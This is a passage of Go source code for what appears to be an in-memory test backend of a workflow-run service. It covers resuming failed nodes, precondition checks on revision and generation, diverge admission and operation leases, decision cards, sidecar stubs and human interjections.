		return nil, fmt.Errorf("%w: node %s is %s", run.ErrRunConflict, req.NodeAddr, node.Status)
	}
	if sum != nil {
		if req.ExpectedRevision != 0 && req.ExpectedRevision != st.Revision {
			expected, actual := req.ExpectedRevision, st.Revision
			return &run.ResumeFailedNodeResp{
				Accepted:   false,
				RunID:      runID,
				NodeAddr:   req.NodeAddr,
				Status:     node.Status,
				Generation: sum.Generation,
				ErrorCode:  run.ErrCodeConflict,
				StableCode: run.ErrCodeStaleGeneration,
				ErrorMeta: &run.ErrorMeta{
					ExpectedRevision: &expected,
					ActualRevision:   &actual,
					ActualStatus:     string(node.Status),
					Retryable:        boolPtr(false),
				},
				ErrorMessage: fmt.Sprintf("stale run revision: expected %d, actual %d", expected, actual),
			}, nil
		}
		if req.ExpectedGeneration != 0 && req.ExpectedGeneration != sum.Generation {
			expected, actual := req.ExpectedGeneration, sum.Generation
			return &run.ResumeFailedNodeResp{
				Accepted:   false,
				RunID:      runID,
				NodeAddr:   req.NodeAddr,
				Status:     node.Status,
				Generation: actual,
				ErrorCode:  run.ErrCodeConflict,
				StableCode: run.ErrCodeStaleGeneration,
				ErrorMeta: &run.ErrorMeta{
					ExpectedGeneration: &expected,
					ActualGeneration:   &actual,
					ActualStatus:       string(node.Status),
					Retryable:          boolPtr(false),
				},
				ErrorMessage: fmt.Sprintf("stale node generation: expected %d, actual %d", expected, actual),
			}, nil
		}
		if req.ExpectedControlVersion != 0 && req.ExpectedControlVersion != sum.ControlVersion {
			expected, actual := req.ExpectedControlVersion, sum.ControlVersion
			return &run.ResumeFailedNodeResp{
				Accepted:   false,
				RunID:      runID,
				NodeAddr:   req.NodeAddr,
				Status:     node.Status,
				Generation: sum.Generation,
				ErrorCode:  run.ErrCodeConflict,
				StableCode: run.ErrCodeStaleGeneration,
				ErrorMeta: &run.ErrorMeta{
					ExpectedControlVersion: &expected,
					ActualControlVersion:   &actual,
					ActualStatus:           string(node.Status),
					Retryable:              boolPtr(false),
				},
				ErrorMessage: fmt.Sprintf("stale node control version: expected %d, actual %d", expected, actual),
			}, nil
		}
		if expected := strings.ToUpper(strings.TrimSpace(req.ExpectedStatus)); expected != "" && !strings.EqualFold(expected, string(node.Status)) {
			return &run.ResumeFailedNodeResp{
				Accepted:   false,
				RunID:      runID,
				NodeAddr:   req.NodeAddr,
				Status:     node.Status,
				Generation: sum.Generation,
				ErrorCode:  run.ErrCodeConflict,
				StableCode: run.ErrCodeInvalidState,
				ErrorMeta: &run.ErrorMeta{
					ExpectedStatus: expected,
					ActualStatus:   string(node.Status),
					Retryable:      boolPtr(false),
				},
				ErrorMessage: fmt.Sprintf("unexpected node status: expected %s, actual %s", expected, node.Status),
			}, nil
		}
	}
	source := req.Source
	if source.Kind == "" {
		source = session.CallerSource{Kind: session.CallerKindHuman}
	}
	source = source.Normalize()
	node.CurrentEpoch++
	node.Status = run.StatusQueuedSlot
	st.Status = run.RunStatusRunning
	st.Revision++
	b.nextGeneration++
	gen := b.nextGeneration
	if len(req.BoardConversation) > 0 {
		node.Conversation = append([]session.ConversationEntry(nil), req.BoardConversation...)
	}
	msg := strings.TrimSpace(req.Message)
	if msg != "" {
		next := uint64(len(node.Conversation) + 1)
		if req.BoardNextTimelineSeq >= next {
			next = req.BoardNextTimelineSeq + 1
		}
		node.Conversation = append(node.Conversation, session.ConversationEntry{
			ID:          guidanceID,
			TimelineSeq: next,
			Epoch:       gen,
			Kind:        session.ConversationKindHumanMessage,
			Text:        msg,
			CreatedAt:   time.Now().UTC(),
			Source:      source,
		})
	}
	for i := range st.Nodes {
		sum := &st.Nodes[i]
		if sum.CanonicalAddress != req.NodeAddr && sum.Address != req.NodeAddr {
			continue
		}
		sum.Status = run.StatusQueuedSlot
		sum.CurrentEpoch = node.CurrentEpoch
		sum.Generation = gen
		if msg != "" {
			sum.ResumeGuidanceID = guidanceID
			sum.ResumeGuidanceSource = source
			sum.ResumeGuidanceMessage = msg
			sum.ResumeGuidanceGeneration = gen
		}
	}
	return &run.ResumeFailedNodeResp{
		Accepted:      true,
		RunID:         runID,
		NodeAddr:      req.NodeAddr,
		Status:        run.StatusQueuedSlot,
		Generation:    gen,
		QCRoundBudget: 8,
		CheckpointRef: "ckpt/" + req.NodeAddr,
		GuidanceID:    guidanceID,
		RunStatus:     run.RunStatusRunning,
	}, nil
}

func findMemNodeSummary(st *run.GetRunStateResp, nodeAddr string) *run.NodeRunSummary {
	for i := range st.Nodes {
		if st.Nodes[i].CanonicalAddress == nodeAddr || st.Nodes[i].Address == nodeAddr {
			return &st.Nodes[i]
		}
	}
	return nil
}

func isAcceptedResumeRetry(sum *run.NodeRunSummary, req *run.ResumeFailedNodeReq) bool {
	if sum.ResumeGuidanceGeneration == 0 || sum.ResumeGuidanceGeneration != sum.Generation {
		return false
	}
	guidanceID := strings.TrimSpace(req.GuidanceID)
	msg := strings.TrimSpace(req.Message)
	switch {
	case guidanceID != "":
		return sum.ResumeGuidanceID != "" && sum.ResumeGuidanceID == guidanceID
	case msg != "":
		return sum.ResumeGuidanceID != "" && strings.TrimSpace(sum.ResumeGuidanceMessage) == msg
	case req.ExpectedGeneration != 0:
		return sum.Generation == req.ExpectedGeneration+1
	default:
		return false
	}
}

func (b *memBackend) CheckControlPreconditions(_ context.Context, runID string, req *run.ControlPreconditionReq) (*run.ControlPreconditionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	return b.checkMemControlPreconditionsLocked(runID, st, req), nil
}

func (b *memBackend) checkMemControlPreconditionsLocked(runID string, st *run.GetRunStateResp, req *run.ControlPreconditionReq) *run.ControlPreconditionResp {
	if req == nil {
		req = &run.ControlPreconditionReq{}
	}
	resp := &run.ControlPreconditionResp{
		Accepted:  true,
		RunID:     runID,
		NodeAddr:  strings.TrimSpace(req.NodeAddr),
		RunStatus: st.Status,
		Revision:  st.Revision,
	}
	if req.NodeAddr != "" {
		sum := findMemNodeSummary(st, strings.TrimSpace(req.NodeAddr))
		if sum == nil {
			resp.Accepted = false
			resp.ErrorCode = run.ErrCodeNotFound
			resp.ErrorMessage = fmt.Sprintf("node %q not found", req.NodeAddr)
			return resp
		}
		resp.Status = sum.Status
		resp.Generation = sum.Generation
		resp.ControlVersion = sum.ControlVersion
		if req.ExpectedRevision != 0 && req.ExpectedRevision != st.Revision {
			expected, actual := req.ExpectedRevision, st.Revision
			resp.Accepted = false
			resp.ErrorCode = run.ErrCodeConflict
			resp.StableCode = run.ErrCodeStaleGeneration
			resp.ErrorMeta = &run.ErrorMeta{ExpectedRevision: &expected, ActualRevision: &actual, ActualStatus: string(sum.Status), Retryable: boolPtr(false)}
			return resp
		}
		if req.ExpectedGeneration != 0 && req.ExpectedGeneration != sum.Generation {
			expected, actual := req.ExpectedGeneration, sum.Generation
			resp.Accepted = false
			resp.ErrorCode = run.ErrCodeConflict
			resp.StableCode = run.ErrCodeStaleGeneration
			resp.ErrorMeta = &run.ErrorMeta{ExpectedGeneration: &expected, ActualGeneration: &actual, ActualStatus: string(sum.Status), Retryable: boolPtr(false)}
			return resp
		}
		if req.ExpectedControlVersion != 0 && req.ExpectedControlVersion != sum.ControlVersion {
			expected, actual := req.ExpectedControlVersion, sum.ControlVersion
			resp.Accepted = false
			resp.ErrorCode = run.ErrCodeConflict
			resp.StableCode = run.ErrCodeStaleGeneration
			resp.ErrorMeta = &run.ErrorMeta{ExpectedControlVersion: &expected, ActualControlVersion: &actual, ActualStatus: string(sum.Status), Retryable: boolPtr(false)}
			return resp
		}
		if expected := strings.ToUpper(strings.TrimSpace(req.ExpectedStatus)); expected != "" && !strings.EqualFold(expected, string(sum.Status)) {
			resp.Accepted = false
			resp.ErrorCode = run.ErrCodeConflict
			resp.StableCode = run.ErrCodeInvalidState
			resp.ErrorMeta = &run.ErrorMeta{ExpectedStatus: expected, ActualStatus: string(sum.Status), Retryable: boolPtr(false)}
			return resp
		}
		return resp
	}
	if req.ExpectedRevision != 0 && req.ExpectedRevision != st.Revision {
		expected, actual := req.ExpectedRevision, st.Revision
		resp.Accepted = false
		resp.ErrorCode = run.ErrCodeConflict
		resp.StableCode = run.ErrCodeStaleGeneration
		resp.ErrorMeta = &run.ErrorMeta{ExpectedRevision: &expected, ActualRevision: &actual, ActualStatus: string(st.Status), Retryable: boolPtr(false)}
		return resp
	}
	if expected := strings.ToUpper(strings.TrimSpace(req.ExpectedStatus)); expected != "" && !strings.EqualFold(expected, string(st.Status)) {
		resp.Accepted = false
		resp.ErrorCode = run.ErrCodeConflict
		resp.StableCode = run.ErrCodeInvalidState
		resp.ErrorMeta = &run.ErrorMeta{ExpectedStatus: expected, ActualStatus: string(st.Status), Retryable: boolPtr(false)}
		return resp
	}
	return resp
}

type memDivergeAdmission struct {
	token       string
	sourceRunID string
	childRunID  string
	nodeAddr    string
	phase       string
	expected    run.DivergeAdmissionReq
}

func (b *memBackend) memDivergeFenceActiveLocked(runID string) bool {
	for _, res := range b.divergeAdmissions {
		if res.sourceRunID == runID && res.phase == "committing" {
			return true
		}
	}
	return false
}

func (b *memBackend) BeginDivergeAdmission(_ context.Context, runID string, req *run.DivergeAdmissionReq) (*run.DivergeAdmissionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	if req == nil {
		req = &run.DivergeAdmissionReq{}
	}
	check := b.checkMemControlPreconditionsLocked(runID, st, &run.ControlPreconditionReq{
		NodeAddr:               strings.TrimSpace(req.NodeAddr),
		ExpectedStatus:         req.ExpectedStatus,
		ExpectedGeneration:     req.ExpectedGeneration,
		ExpectedControlVersion: req.ExpectedControlVersion,
		ExpectedRevision:       req.ExpectedRevision,
	})
	resp := &run.DivergeAdmissionResp{
		Accepted:       check.Accepted,
		RunID:          runID,
		NodeAddr:       check.NodeAddr,
		RunStatus:      check.RunStatus,
		Status:         check.Status,
		Revision:       check.Revision,
		Generation:     check.Generation,
		ControlVersion: check.ControlVersion,
		ErrorCode:      check.ErrorCode,
		StableCode:     check.StableCode,
		ErrorMessage:   check.ErrorMessage,
		ErrorMeta:      check.ErrorMeta,
	}
	if !check.Accepted {
		return resp, nil
	}
	if b.divergeAdmissions == nil {
		b.divergeAdmissions = make(map[string]memDivergeAdmission)
	}
	b.divergeFenceSeq++
	token := fmt.Sprintf("diverge-fence-%d", b.divergeFenceSeq)
	record := memDivergeAdmission{
		token:       token,
		sourceRunID: runID,
		childRunID:  strings.TrimSpace(req.ChildRunID),
		nodeAddr:    strings.TrimSpace(req.NodeAddr),
		phase:       "reserved",
		expected:    *req,
	}
	b.divergeAdmissions[token] = record
	resp.Token = token
	return resp, nil
}

func (b *memBackend) CommitDivergeAdmission(_ context.Context, runID string, req *run.DivergeAdmissionReq) (*run.DivergeAdmissionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil || strings.TrimSpace(req.Token) == "" {
		return &run.DivergeAdmissionResp{Accepted: false, ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "diverge admission token is required"}, nil
	}
	decision := b.commitMemDivergeAdmissionRecordLocked(runID, req.Token, strings.TrimSpace(req.ChildRunID))
	if decision != nil {
		return decision, nil
	}
	record := b.divergeAdmissions[req.Token]
	resp := &run.DivergeAdmissionResp{Accepted: true, Token: req.Token, RunID: runID, NodeAddr: record.nodeAddr}
	if st, ok := b.runs[runID]; ok {
		resp.RunStatus = st.Status
		resp.Revision = st.Revision
		if sum := findMemNodeSummary(st, record.nodeAddr); sum != nil {
			resp.Status = sum.Status
			resp.Generation = sum.Generation
			resp.ControlVersion = sum.ControlVersion
		}
	}
	return resp, nil
}

func (b *memBackend) ReleaseDivergeAdmission(_ context.Context, runID string, req *run.DivergeAdmissionReq) (*run.DivergeAdmissionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil || strings.TrimSpace(req.Token) == "" {
		return &run.DivergeAdmissionResp{Accepted: true, RunID: runID}, nil
	}
	record, ok := b.divergeAdmissions[req.Token]
	if ok {
		childRunID := strings.TrimSpace(req.ChildRunID)
		if childRunID != "" && record.childRunID != "" && childRunID != record.childRunID {
			return &run.DivergeAdmissionResp{Accepted: false, Token: req.Token, RunID: runID, ErrorCode: run.ErrCodeConflict, StableCode: run.ErrCodeInvalidState, ErrorMessage: "diverge admission reservation belongs to a different child run"}, nil
		}
		delete(b.divergeAdmissions, req.Token)
	}
	return &run.DivergeAdmissionResp{Accepted: true, Token: req.Token, RunID: runID}, nil
}

func (b *memBackend) ReserveDivergeOperation(_ context.Context, req *run.ReserveDivergeOperationReq) (*run.ReserveDivergeOperationResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.divergeOps == nil {
		b.divergeOps = make(map[string]run.DivergeOperationRecord)
	}
	if req == nil {
		req = &run.ReserveDivergeOperationReq{}
	}
	identity := strings.TrimSpace(req.OperationIdentity)
	if identity == "" || strings.TrimSpace(req.RequestFingerprint) == "" {
		return &run.ReserveDivergeOperationResp{ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "operation_identity and request_fingerprint are required"}, nil
	}
	now := time.Now().UTC()
	lease := 10 * time.Minute
	if req.LeaseSeconds > 0 {
		lease = time.Duration(req.LeaseSeconds) * time.Second
	}
	conflict := func(rec run.DivergeOperationRecord, msg string) (*run.ReserveDivergeOperationResp, error) {
		recCopy := rec
		return &run.ReserveDivergeOperationResp{
			Conflict:     true,
			TargetRunID:  rec.TargetRunID,
			Record:       &recCopy,
			ErrorCode:    run.ErrCodeIdempotencyConflict,
			StableCode:   run.ErrCodeIdempotencyConflict,
			ErrorMessage: msg,
		}, nil
	}
	if existing, ok := b.divergeOps[identity]; ok {
		if existing.RequestFingerprint != req.RequestFingerprint {
			return conflict(existing, "operation already used with a different request fingerprint")
		}
		switch existing.Phase {
		case run.DivergeOperationPhaseCommitted:
			rec := existing
			return &run.ReserveDivergeOperationResp{Replayed: true, TargetRunID: existing.TargetRunID, Record: &rec}, nil
		case run.DivergeOperationPhaseReserved:
			if existing.OwnerToken != "" && existing.LeaseExpiresAt.After(now) {
				rec := existing
				return &run.ReserveDivergeOperationResp{InProgress: true, TargetRunID: existing.TargetRunID, Record: &rec}, nil
			}
		}
		if requested := strings.TrimSpace(req.TargetRunID); requested != "" && existing.TargetRunID != "" && requested != existing.TargetRunID {
			return conflict(existing, "operation is bound to a different target_run_id")
		}
		b.divergeOpSeq++
		owner := fmt.Sprintf("owner-%d", b.divergeOpSeq)
		existing.Phase = run.DivergeOperationPhaseReserved
		existing.OwnerToken = owner
		existing.ErrorCode = ""
		existing.ErrorMessage = ""
		existing.UpdatedAt = now
		existing.LeaseExpiresAt = now.Add(lease)
		b.divergeOps[identity] = existing
		rec := existing
		return &run.ReserveDivergeOperationResp{Reserved: true, Takeover: true, OwnerToken: owner, TargetRunID: existing.TargetRunID, Record: &rec}, nil
	}
	targetRunID := strings.TrimSpace(req.TargetRunID)
	if targetRunID == "" {
		b.divergeOpSeq++
		targetRunID = fmt.Sprintf("run-idem-%d", b.divergeOpSeq)
	}
	for other, rec := range b.divergeOps {
		if other != identity && rec.TargetRunID == targetRunID {
			return conflict(rec, "target run is already owned by another operation")
		}
	}
	b.divergeOpSeq++
	owner := fmt.Sprintf("owner-%d", b.divergeOpSeq)
	rec := run.DivergeOperationRecord{
		OperationIdentity:     identity,
		RequestFingerprint:    req.RequestFingerprint,
		RawRequestFingerprint: req.RawRequestFingerprint,
		SourceRunID:           req.SourceRunID,
		NodeAddr:              req.NodeAddr,
		TargetRunID:           targetRunID,
		Phase:                 run.DivergeOperationPhaseReserved,
		OwnerToken:            owner,
		CreatedAt:             now,
		UpdatedAt:             now,
		LeaseExpiresAt:        now.Add(lease),
	}
	b.divergeOps[identity] = rec
	recCopy := rec
	return &run.ReserveDivergeOperationResp{Reserved: true, OwnerToken: owner, TargetRunID: targetRunID, Record: &recCopy}, nil
}

func (b *memBackend) CompleteDivergeOperation(_ context.Context, req *run.CompleteDivergeOperationReq) (*run.CompleteDivergeOperationResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil || req.Result == nil {
		return &run.CompleteDivergeOperationResp{ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "operation_identity and result are required"}, nil
	}
	identity := strings.TrimSpace(req.OperationIdentity)
	existing, ok := b.divergeOps[identity]
	if !ok {
		return &run.CompleteDivergeOperationResp{ErrorCode: run.ErrCodeNotFound, ErrorMessage: "diverge operation not found"}, nil
	}
	if existing.Phase == run.DivergeOperationPhaseCommitted {
		rec := existing
		return &run.CompleteDivergeOperationResp{OK: true, Record: &rec}, nil
	}
	if token := strings.TrimSpace(req.OwnerToken); token != "" && existing.OwnerToken != "" && token != existing.OwnerToken {
		rec := existing
		return &run.CompleteDivergeOperationResp{Record: &rec, ErrorCode: run.ErrCodeConflict, ErrorMessage: "diverge operation reservation was superseded"}, nil
	}
	result := *req.Result
	if result.RunID == "" {
		result.RunID = existing.TargetRunID
	}
	if result.RunID != existing.TargetRunID {
		rec := existing
		return &run.CompleteDivergeOperationResp{Record: &rec, ErrorCode: run.ErrCodeConflict, ErrorMessage: "result run does not match reserved target run"}, nil
	}
	existing.Phase = run.DivergeOperationPhaseCommitted
	existing.Result = &result
	existing.ErrorCode = ""
	existing.ErrorMessage = ""
	existing.UpdatedAt = time.Now().UTC()
	existing.LeaseExpiresAt = time.Time{}
	b.divergeOps[identity] = existing
	rec := existing
	return &run.CompleteDivergeOperationResp{OK: true, Record: &rec}, nil
}

func (b *memBackend) FailDivergeOperation(_ context.Context, req *run.FailDivergeOperationReq) (*run.FailDivergeOperationResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil || strings.TrimSpace(req.OperationIdentity) == "" {
		return &run.FailDivergeOperationResp{ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "operation_identity is required"}, nil
	}
	identity := strings.TrimSpace(req.OperationIdentity)
	existing, ok := b.divergeOps[identity]
	if !ok {
		return &run.FailDivergeOperationResp{ErrorCode: run.ErrCodeNotFound, ErrorMessage: "diverge operation not found"}, nil
	}
	if existing.Phase == run.DivergeOperationPhaseCommitted {
		rec := existing
		return &run.FailDivergeOperationResp{OK: true, Record: &rec}, nil
	}
	if token := strings.TrimSpace(req.OwnerToken); token != "" && existing.OwnerToken != "" && token != existing.OwnerToken {
		rec := existing
		return &run.FailDivergeOperationResp{Record: &rec, ErrorCode: run.ErrCodeConflict, ErrorMessage: "diverge operation reservation was superseded"}, nil
	}
	existing.Phase = run.DivergeOperationPhaseFailed
	existing.ErrorCode = strings.TrimSpace(req.ErrorCode)
	existing.ErrorMessage = strings.TrimSpace(req.ErrorMessage)
	existing.OwnerToken = ""
	existing.UpdatedAt = time.Now().UTC()
	existing.LeaseExpiresAt = time.Time{}
	b.divergeOps[identity] = existing
	rec := existing
	return &run.FailDivergeOperationResp{OK: true, Record: &rec}, nil
}

func (b *memBackend) GetDivergeOperation(_ context.Context, req *run.GetDivergeOperationReq) (*run.GetDivergeOperationResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil {
		return &run.GetDivergeOperationResp{}, nil
	}
	rec, ok := b.divergeOps[strings.TrimSpace(req.OperationIdentity)]
	if !ok {
		return &run.GetDivergeOperationResp{}, nil
	}
	recCopy := rec
	return &run.GetDivergeOperationResp{Found: true, Record: &recCopy}, nil
}

func (b *memBackend) commitMemDivergeAdmissionLocked(commit *run.DivergeAdmissionCommit) *run.DivergeAdmissionResp {
	if commit == nil || strings.TrimSpace(commit.Token) == "" {
		return nil
	}
	return b.commitMemDivergeAdmissionRecordLocked(commit.SourceRunID, commit.Token, strings.TrimSpace(commit.ChildRunID))
}

func (b *memBackend) commitMemDivergeAdmissionRecordLocked(runID, token, childRunID string) *run.DivergeAdmissionResp {
	record, ok := b.divergeAdmissions[token]
	if !ok || record.sourceRunID != runID || (childRunID != "" && record.childRunID != "" && record.childRunID != childRunID) {
		return &run.DivergeAdmissionResp{
			Accepted:     false,
			RunID:        runID,
			ErrorCode:    run.ErrCodeConflict,
			StableCode:   run.ErrCodeInvalidState,
			ErrorMessage: "diverge admission reservation is missing or expired",
			ErrorMeta:    &run.ErrorMeta{RunID: runID, Retryable: boolPtr(true)},
		}
	}
	st, exists := b.runs[runID]
	if !exists {
		return &run.DivergeAdmissionResp{Accepted: false, RunID: runID, ErrorCode: run.ErrCodeNotFound, ErrorMessage: "run not found"}
	}
	check := b.checkMemControlPreconditionsLocked(runID, st, &run.ControlPreconditionReq{
		NodeAddr:               record.nodeAddr,
		ExpectedStatus:         record.expected.ExpectedStatus,
		ExpectedGeneration:     record.expected.ExpectedGeneration,
		ExpectedControlVersion: record.expected.ExpectedControlVersion,
		ExpectedRevision:       record.expected.ExpectedRevision,
	})
	if !check.Accepted {
		delete(b.divergeAdmissions, token)
		return &run.DivergeAdmissionResp{
			Accepted:       false,
			RunID:          runID,
			NodeAddr:       record.nodeAddr,
			RunStatus:      st.Status,
			Status:         check.Status,
			Revision:       st.Revision,
			Generation:     check.Generation,
			ControlVersion: check.ControlVersion,
			ErrorCode:      check.ErrorCode,
			StableCode:     check.StableCode,
			ErrorMessage:   check.ErrorMessage,
			ErrorMeta:      check.ErrorMeta,
		}
	}
	record.phase = "committing"
	b.divergeAdmissions[token] = record
	return nil
}

func (b *memBackend) ListDecisions(_ context.Context, runID string, req *run.ListDecisionsReq) (*run.ListDecisionsResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if _, ok := b.runs[runID]; !ok {
		return nil, run.ErrRunNotFound
	}
	if err := b.decisionErrs[runID]; err != nil {
		return nil, err
	}
	call := run.ListDecisionsReq{}
	if req != nil {
		call = *req
	}
	b.decisionRunIDs = append(b.decisionRunIDs, runID)
	b.decisionCalls = append(b.decisionCalls, call)

	cards := make([]run.DecisionCard, 0, len(b.decisionCards[runID]))
	cards = append(cards, b.decisionCards[runID]...)
	prefix := runID + "\x00"
	for k, n := range b.nodes {
		if strings.HasPrefix(k, prefix) {
			cards = append(cards, n.DecisionCards...)
		}
	}
	for _, parked := range b.runTrapCards {
		cards = append(cards, parked...)
	}
	out := make([]run.DecisionCard, 0, len(cards))
	for _, card := range cards {
		if call.NodeAddr != "" && card.NodeAddr != call.NodeAddr {
			continue
		}
		if !b.decisionIgnoreStatus && call.Status != "" && card.Status != call.Status {
			continue
		}
		out = append(out, card)
	}
	return &run.ListDecisionsResp{RunID: runID, Decisions: out}, nil
}

func (b *memBackend) ListNodeTrapDecisions(_ context.Context, runID, nodeAddr string) (*run.ListDecisionsResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if _, ok := b.runs[runID]; !ok {
		return nil, run.ErrRunNotFound
	}
	parked := b.runTrapCards[nodeAddr]
	out := make([]run.DecisionCard, 0, len(parked))
	out = append(out, parked...)
	return &run.ListDecisionsResp{RunID: runID, Decisions: out}, nil
}

func (b *memBackend) GetNodeState(_ context.Context, runID, nodeAddr string) (*run.GetNodeStateResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.getNodeStateCalls = append(b.getNodeStateCalls, runID+"\x00"+nodeAddr)
	if err, ok := b.nodeStateErr[nodeAddr]; ok {
		return nil, err
	}
	n, ok := b.nodes[runID+"\x00"+nodeAddr]
	if !ok {
		return nil, run.ErrNodeNotFound
	}
	cp := *n
	return &cp, nil
}

// SidecarAsk defaults to a NODE_NOT_RUNNING business rejection: without an injected worker answer
// there is no live sidecar to serve a turn.
func (b *memBackend) SidecarAsk(_ context.Context, workerAppID string, req runner.SidecarAskRequest) (runner.SidecarAskResponse, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.sidecarWorkerAppIDs = append(b.sidecarWorkerAppIDs, workerAppID)
	b.sidecarAskCalls = append(b.sidecarAskCalls, req)
	if b.sidecarAskErr != nil {
		return runner.SidecarAskResponse{}, b.sidecarAskErr
	}
	if b.sidecarAskResp == nil {
		return runner.SidecarAskResponse{}, &runner.SidecarRPCError{Code: runner.SidecarErrorNodeNotRunning}
	}
	return *b.sidecarAskResp, nil
}

// SidecarGet defaults to the optimistic-empty projection.
func (b *memBackend) SidecarGet(_ context.Context, workerAppID string, _ runner.SidecarGetRequest) (runner.SidecarGetResponse, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.sidecarWorkerAppIDs = append(b.sidecarWorkerAppIDs, workerAppID)
	if b.sidecarGetErr != nil {
		return runner.SidecarGetResponse{}, b.sidecarGetErr
	}
	if b.sidecarGetResp == nil {
		return runner.SidecarGetResponse{Roles: []runner.SidecarSessionStatus{}}, nil
	}
	return *b.sidecarGetResp, nil
}

// SidecarReset defaults to the idempotent closed:false answer.
func (b *memBackend) SidecarReset(_ context.Context, workerAppID string, _ runner.SidecarResetRequest) (runner.SidecarResetResponse, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.sidecarWorkerAppIDs = append(b.sidecarWorkerAppIDs, workerAppID)
	if b.sidecarResetErr != nil {
		return runner.SidecarResetResponse{}, b.sidecarResetErr
	}
	if b.sidecarResetResp == nil {
		return runner.SidecarResetResponse{Closed: false}, nil
	}
	return *b.sidecarResetResp, nil
}

func (b *memBackend) EnqueueInterjection(_ context.Context, runID, nodeAddr string, req *run.EnqueueInterjectionReq) (*run.EnqueueInterjectionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if err, ok := b.boardInterjectErr[nodeAddr]; ok {
		return nil, err
	}
	n, ok := b.nodes[runID+"\x00"+nodeAddr]
	if !ok {
		return nil, run.ErrNodeNotFound
	}
	// Mirror NodeActor.EnqueueInterjection's fail-closed wake matrix so handler tests exercise
	// the real 409/200 contracts instead of a permissive stub.
	if n.Status == run.StatusSucceeded || n.Status == run.StatusFallbackTriggered {
		return nil, fmt.Errorf("%w: node status %s cannot accept a board message", run.ErrInvalidState, n.Status)
	}
	if n.Status == run.StatusWaitingHuman {
		for i := range n.DecisionCards {
			card := n.DecisionCards[i]
			if card.Status != run.DecisionStatusPending {
				continue
			}
			if card.Kind == run.DecisionKindTrapHuman || card.Kind == run.DecisionKindTrapPRClosed {
				return nil, fmt.Errorf("%w: pending %s decision %q must be resolved with SubmitDecision", run.ErrInvalidDecision, card.Kind, card.CardID)
			}
		}
	}
	b.interjectCalls = append(b.interjectCalls, *req)
	now := time.Now().UTC()
	n.Conversation = append(n.Conversation, session.ConversationEntry{
		ID:          fmt.Sprintf("conv-%d", len(n.Conversation)+1),
		TimelineSeq: uint64(len(n.Conversation) + 1),
		Epoch:       n.CurrentEpoch,
		Kind:        session.ConversationKindHumanMessage,
		Text:        req.Message,
		CreatedAt:   now,
	})
	n.PendingUnrepliedHumanCount++
	if !req.RunPaused && !n.ManualPaused && n.Status != run.StatusPaused {
		if n.Status == run.StatusFailed || n.Status == run.StatusWaitingHuman {
			n.CurrentEpoch++
			n.Status = run.StatusQueuedSlot
			for i := range n.DecisionCards {
				if n.DecisionCards[i].Status == run.DecisionStatusPending {
					n.DecisionCards[i].Status = run.DecisionStatusAnswered
					n.DecisionCards[i].SelectedOption = req.Message
				}
			}
		}
		if st, ok := b.runs[runID]; ok {
			st.Status = run.RunStatusRunning
			if summary, ok := b.runSummaries[runID]; ok {
				summary.Status = run.RunStatusRunning
				b.runSummaries[runID] = summary
			}
		}
	}
	rec := run.InterjectionRecord{
		ID:                  "inj-1",
		Message:             req.Message,
		WaitForConfirmation: req.WaitForConfirmation,
		Status:              run.InterjectionStatusPending,
		CreatedAt:           time.Now().UTC(),
	}
	n.InterjectionLog = append(n.InterjectionLog, rec)
	n.PendingInterjections = append(n.PendingInterjections, session.HumanInterjection{
		ID:                  rec.ID,
		Message:             rec.Message,
		WaitForConfirmation: rec.WaitForConfirmation,
	})
	return &run.EnqueueInterjectionResp{
		ID:                  rec.ID,
		WaitForConfirmation: rec.WaitForConfirmation,
		Status:              rec.Status,
		QueuedCount:         len(n.PendingInterjections),
	}, nil
}

func (b *memBackend) SubmitDecision(_ context.Context, runID, nodeAddr string, req *run.SubmitDecisionReq) (*run.SubmitDecisionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.submitCalls = append(b.submitCalls, *req)
	if err, ok := b.invalidDecision[req.CardID]; ok {
		return nil, err
	}
	n, ok := b.nodes[runID+"\x00"+nodeAddr]
	if !ok {
		return nil, fmt.Errorf("%w: card %q not found", run.ErrInvalidDecision, req.CardID)
	}
	for i := range n.DecisionCards {
		if n.DecisionCards[i].CardID == req.CardID {
			if n.DecisionCards[i].Status != run.DecisionStatusPending {
				return nil, fmt.Errorf("%w: decision card %q already %s", run.ErrInvalidDecision, req.CardID, n.DecisionCards[i].Status)
			}
			now := time.Now().UTC()
			n.DecisionCards[i].Status = run.DecisionStatusAnswered
			n.DecisionCards[i].SelectedOption = req.SelectedOption
			n.DecisionCards[i].AnswerText = req.AnswerText
			n.DecisionCards[i].Answers = req.Answers
			n.DecisionCards[i].AnsweredAt = &now
			autoResumed := !req.RunPaused && !n.ManualPaused
			if autoResumed {
				n.CurrentEpoch++
				n.Status = run.StatusQueuedSlot
			}
			cardCopy := n.DecisionCards[i]
			return &run.SubmitDecisionResp{
				Accepted:    true,
				Card:        &cardCopy,
				Epoch:       n.CurrentEpoch,
				Status:      n.Status,
				AutoResumed: autoResumed,
			}, nil
		}
	}
	return nil, fmt.Errorf("%w: decision card %q not found", run.ErrInvalidDecision, req.CardID)
}

func (b *memBackend) SubmitTrapDecision(_ context.Context, runID string, req *run.SubmitTrapDecisionReq) (*run.SubmitTrapDecisionResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.submitTrapCalls = append(b.submitTrapCalls, *req)
	if _, ok := b.runs[runID]; !ok {
